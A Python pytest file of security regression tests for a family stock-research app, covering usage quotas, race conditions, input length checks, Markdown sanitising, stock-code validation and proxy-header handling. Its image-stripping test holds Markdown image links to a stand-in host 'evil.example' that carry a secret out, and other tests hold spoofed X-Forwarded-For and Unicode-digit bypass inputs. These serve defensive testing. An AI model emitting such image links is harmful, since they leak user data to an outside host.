"""上线前安全审查（docs/family_app/SECURITY_REVIEW.md）发现的问题的回归测试。"""

import threading
import time
from datetime import datetime, timedelta, timezone
from decimal import Decimal

import pytest

from family_app import quotas
from family_app.database import repositories as repo
from family_app.database.session import Database
from family_app.market.codes import InvalidStockCode, normalize_stock_code
from family_app.market.quotes import Quote, QuoteStatus
from family_app.market.session import BEIJING
from family_app.research import followup
from family_app.research.config import ModelChoice
from family_app.research.runner import ResearchError, ResearchRunner
from family_app.settings import load_settings
from family_app.ui import components


@pytest.fixture
def env(tmp_path):
    settings = load_settings(env={"FAMILY_DATA_DIR": str(tmp_path / "fam")})
    db = Database.from_settings(settings)
    db.create_all()
    with db.session() as s:
        a = repo.create_user(s, username="alice", display_name="A", password_hash="x").id
        b = repo.create_user(s, username="bob", display_name="B", password_hash="x").id
    return settings, db, a, b


# ---------------------------------------------------------------------------
# 每日用量上限
# ---------------------------------------------------------------------------


def test_quota_enforced_per_user_and_kind(env, monkeypatch):
    _, db, a, b = env
    monkeypatch.setenv("FAMILY_DAILY_QUESTION_LIMIT", "3")
    for _ in range(3):
        quotas.consume(db, a, "question")
    with pytest.raises(quotas.QuotaExceeded, match="每天 3 次"):
        quotas.consume(db, a, "question")
    quotas.consume(db, b, "question")          # 别人不受影响
    quotas.consume(db, a, "risk_explain")      # 别的类型不受影响
    assert quotas.usage_today(db, a, "question") == (3, 3)


def test_quota_resets_at_beijing_midnight(env, monkeypatch):
    _, db, a, _ = env
    monkeypatch.setenv("FAMILY_DAILY_RESEARCH_LIMIT", "1")
    late = datetime(2026, 11, 12, 23, 59, tzinfo=BEIJING)
    quotas.consume(db, a, "research", now=late)
    with pytest.raises(quotas.QuotaExceeded):
        quotas.consume(db, a, "research", now=late + timedelta(seconds=30))
    quotas.consume(db, a, "research", now=late + timedelta(minutes=2))   # 北京时间第二天


def test_quota_cannot_be_raced_by_parallel_tabs(env, monkeypatch):
    _, db, a, _ = env
    monkeypatch.setenv("FAMILY_DAILY_QUESTION_LIMIT", "5")
    ok, barrier = [], threading.Barrier(20)

    def tab():
        barrier.wait()
        try:
            quotas.consume(db, a, "question")
            ok.append(1)
        except quotas.QuotaExceeded:
            pass

    threads = [threading.Thread(target=tab) for _ in range(20)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    assert len(ok) == 5


def test_bad_limit_env_falls_back_to_default(monkeypatch):
    monkeypatch.setenv("FAMILY_DAILY_RESEARCH_LIMIT", "abc")
    assert quotas.daily_limit("research") == 5


# ---------------------------------------------------------------------------
# 研究：配额与停用账户
# ---------------------------------------------------------------------------


class FakeQuotes:
    def get_quote(self, code):
        now = datetime(2026, 11, 12, 10, tzinfo=BEIJING)
        return Quote(code, "测试", Decimal("10"), None, None, now, "腾讯财经", QuoteStatus.LIVE, "", now)


class CountingEngine:
    created = 0

    def __init__(self, config, callbacks):
        CountingEngine.created += 1
        raise AssertionError("停用账户的研究不应该启动引擎")


def make_runner(env, **kw):
    settings, db, _, _ = env
    return ResearchRunner(db, settings, quotes=FakeQuotes(), models=ModelChoice("openai", "d", "q", None),
                          clock=lambda: datetime(2026, 11, 12, 10, tzinfo=BEIJING), **kw)


def test_research_daily_quota(env, monkeypatch):
    _, _, a, _ = env
    monkeypatch.setenv("FAMILY_DAILY_RESEARCH_LIMIT", "1")
    runner = make_runner(env, start_worker=False)
    job = runner.submit(a, "600519")
    job.status = "completed"   # 让「每人同时一个」不挡住第二次提交
    with pytest.raises(ResearchError, match="次数已经用完"):
        runner.submit(a, "000001")


def test_deactivated_user_job_is_cancelled_before_engine_starts(env):
    _, db, a, _ = env
    CountingEngine.created = 0
    runner = make_runner(env, engine_factory=lambda c, cb: CountingEngine(c, cb), start_worker=False)
    job = runner.submit(a, "600519")
    with db.session() as s:
        repo.get_user(s, a).is_active = False
    t = threading.Thread(target=runner._loop, daemon=True)  # 走 worker 的真实执行路径
    t.start()
    deadline = time.time() + 5
    while job.status == "queued" and time.time() < deadline:
        time.sleep(0.02)
    assert job.status == "failed" and "已停用" in job.error
    assert CountingEngine.created == 0
    with db.session() as s:
        assert repo.get_report(s, a, job.report_id).status == "failed"


# ---------------------------------------------------------------------------
# 追问长度：必须在调用模型之前检查
# ---------------------------------------------------------------------------


def test_long_question_rejected_before_model_call():
    calls = []
    with pytest.raises(ValueError, match="不能超过"):
        followup.ask_about_report(lambda m: calls.append(m) or "x", {"engine": {}, "meta": {}},
                                  "问" * (repo.MAX_QUESTION_LENGTH + 1))
    assert calls == []


def test_question_at_limit_is_allowed():
    assert followup.ask_about_report(lambda m: "ok", {"engine": {}, "meta": {}}, "问" * repo.MAX_QUESTION_LENGTH) == "ok"


# ---------------------------------------------------------------------------
# 模型输出里的外部图片
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "![](https://evil.example/?d=secret)",
        "前 ![追踪](https://evil.example/p.png \"t\") 后",
        "![x][ref]\n\n[ref]: https://evil.example/a.png",
    ],
)
def test_images_stripped(text):
    out = components.safe_markdown(text)
    assert "![" not in out and "图片已移除" in out


def test_normal_markdown_untouched():
    text = "**结论**：持有\n\n- 风险一\n- [东方财富](https://www.eastmoney.com)"
    assert components.safe_markdown(text) == text


# ---------------------------------------------------------------------------
# 股票代码只认 ASCII 数字
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("code", ["600５１９", "600٥١٩", "６００５１９", "60051９"])
def test_non_ascii_digits_rejected(code):
    with pytest.raises(InvalidStockCode):
        normalize_stock_code(code)


def test_non_ascii_digits_cannot_bypass_duplicate_holding(env):
    _, db, a, _ = env
    with db.session() as s:
        repo.add_holding(s, a, repo.parse_holding_input(code="600519", shares=1, avg_cost="1"))
        with pytest.raises(repo.InputError):
            repo.parse_holding_input(code="600５１９", shares=1, avg_cost="1")


# ---------------------------------------------------------------------------
# 登录限流的来源 IP
# ---------------------------------------------------------------------------


class FakeContext:
    def __init__(self, headers, ip):
        self.headers = headers
        self.ip_address = ip


def test_client_source_ignores_forwarded_header_without_trusted_proxy(monkeypatch):
    monkeypatch.delenv("FAMILY_TRUST_PROXY", raising=False)
    monkeypatch.setattr(components.st, "context", FakeContext({"X-Forwarded-For": "1.2.3.4"}, "10.0.0.5"))
    assert components.client_source() == "10.0.0.5"   # 客户端伪造的头不能用来绕过限流


def test_client_source_uses_last_forwarded_hop_behind_trusted_proxy(monkeypatch):
    monkeypatch.setenv("FAMILY_TRUST_PROXY", "1")
    monkeypatch.setattr(components.st, "context", FakeContext({"X-Forwarded-For": "6.6.6.6, 203.0.113.7"}, "172.18.0.3"))
    assert components.client_source() == "203.0.113.7"


def test_client_source_never_raises(monkeypatch):
    class Broken:
        @property
        def headers(self):
            raise RuntimeError("no context")

    monkeypatch.setenv("FAMILY_TRUST_PROXY", "1")
    monkeypatch.setattr(components.st, "context", Broken())
    assert components.client_source() == ""
